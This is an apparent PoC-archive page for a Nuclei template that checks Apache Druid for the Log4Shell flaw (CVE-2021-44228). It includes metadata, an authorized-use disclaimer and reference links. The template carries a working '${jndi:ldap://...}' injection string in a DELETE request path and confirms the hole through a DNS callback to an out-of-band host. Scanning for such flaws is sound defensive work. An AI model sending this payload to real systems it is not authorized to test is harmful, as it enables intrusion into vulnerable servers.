---
title: 'apache-druid-log4j-rce: Apache Druid - Remote Code Execution (Apache Log4j)'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Apache Druid
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/apache/apache-druid-log4j-rce.yaml
biupoc_url: https://poc.biu.life/ti/df01s4mh8eggwmHgNw35lxK5t6sz8DEe44x1AOp7rFl_e9HVfPuRd_HhUgl2MIJlBA3Gv4dwGPvFaI3YIaO6hk-EAU6xuXKiH9sTb2tnAab5M8B8P4k
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/apache/apache-druid-log4j-rce.yaml
- https://pentest-tools.com/vulnerabilities-exploits/apache-druid-remote-code-execution-apache-log4j_22879
- https://www.tenable.com/plugins/nessus/156753
- https://www.picussecurity.com/resource/blog/simulating-and-preventing-cve-2021-44228-apache-log4j-rce-exploits
- https://www.sysdig.com/blog/exploit-detect-mitigate-log4j-cve
- https://zeropath.com/blog/cve-2021-44228-log4shell-log4j-rce
- https://unit42.paloaltonetworks.com/apache-log4j-vulnerability-cve-2021-44228/
- https://www.huntress.com/threat-library/vulnerabilities/cve-2021-44228
- https://cve.imfht.com/poc_detail/84a20330460cc0a21d35ff3506e0701084e4c673
---

# apache-druid-log4j-rce: Apache Druid - Remote Code Execution (Apache Log4j)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/df01s4mh8eggwmHgNw35lxK5t6sz8DEe44x1AOp7rFl_e9HVfPuRd_HhUgl2MIJlBA3Gv4dwGPvFaI3YIaO6hk-EAU6xuXKiH9sTb2tnAab5M8B8P4k) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Apache Druid
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Apache Druid is vulnerable to RCE due to Log4j.

## PoC

```yaml
id: apache-druid-log4j-rce

info:
  name: Apache Druid - Remote Code Execution (Apache Log4j)
  author: SleepingBag945
  severity: critical
  description: Apache Druid is vulnerable to RCE due to Log4j.
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cve-id: CVE-2021-44228
    cwe-id: CWE-77,CWE-502
    cpe: cpe:2.3:a:apache:druid:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"Apache Druid"
    product: druid
    vendor: apache
  tags: cve,cve2021,rce,jndi,log4j,apache,druid,oast,kev,vuln

http:
  - method: DELETE
    path:
      - "{{BaseURL}}/druid/coordinator/v1/lookups/config/$%7bjndi:ldap:%2f%2f{{interactsh-url}}%2ftea%7d"

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol # Confirms the DNS Interaction
        words:
          - "dns"

      - type: word
        part: header
        words:
          - "application/json"

      - type: status
        status:
          - 404
# digest: 4a0a00473045022100c6ecaccaa4624b6de64baeafdbe248701f62cfbbd2afa6209dc6db646dbb5ef20220411489f2589e7d626b1a0e07d9bff2327b8861f590bf9410c1f5c4c3fb6fbed6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_apache-druid-log4j-rce-apache-druid-remote-code-execution-apache-log4j.yaml`](../../pocs/2025/2025_apache-druid-log4j-rce-apache-druid-remote-code-execution-apache-log4j.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/apache/apache-druid-log4j-rce.yaml
- https://pentest-tools.com/vulnerabilities-exploits/apache-druid-remote-code-execution-apache-log4j_22879
- https://www.tenable.com/plugins/nessus/156753
- https://www.picussecurity.com/resource/blog/simulating-and-preventing-cve-2021-44228-apache-log4j-rce-exploits
- https://www.sysdig.com/blog/exploit-detect-mitigate-log4j-cve
- https://zeropath.com/blog/cve-2021-44228-log4shell-log4j-rce
- https://unit42.paloaltonetworks.com/apache-log4j-vulnerability-cve-2021-44228/
- https://www.huntress.com/threat-library/vulnerabilities/cve-2021-44228
- https://cve.imfht.com/poc_detail/84a20330460cc0a21d35ff3506e0701084e4c673
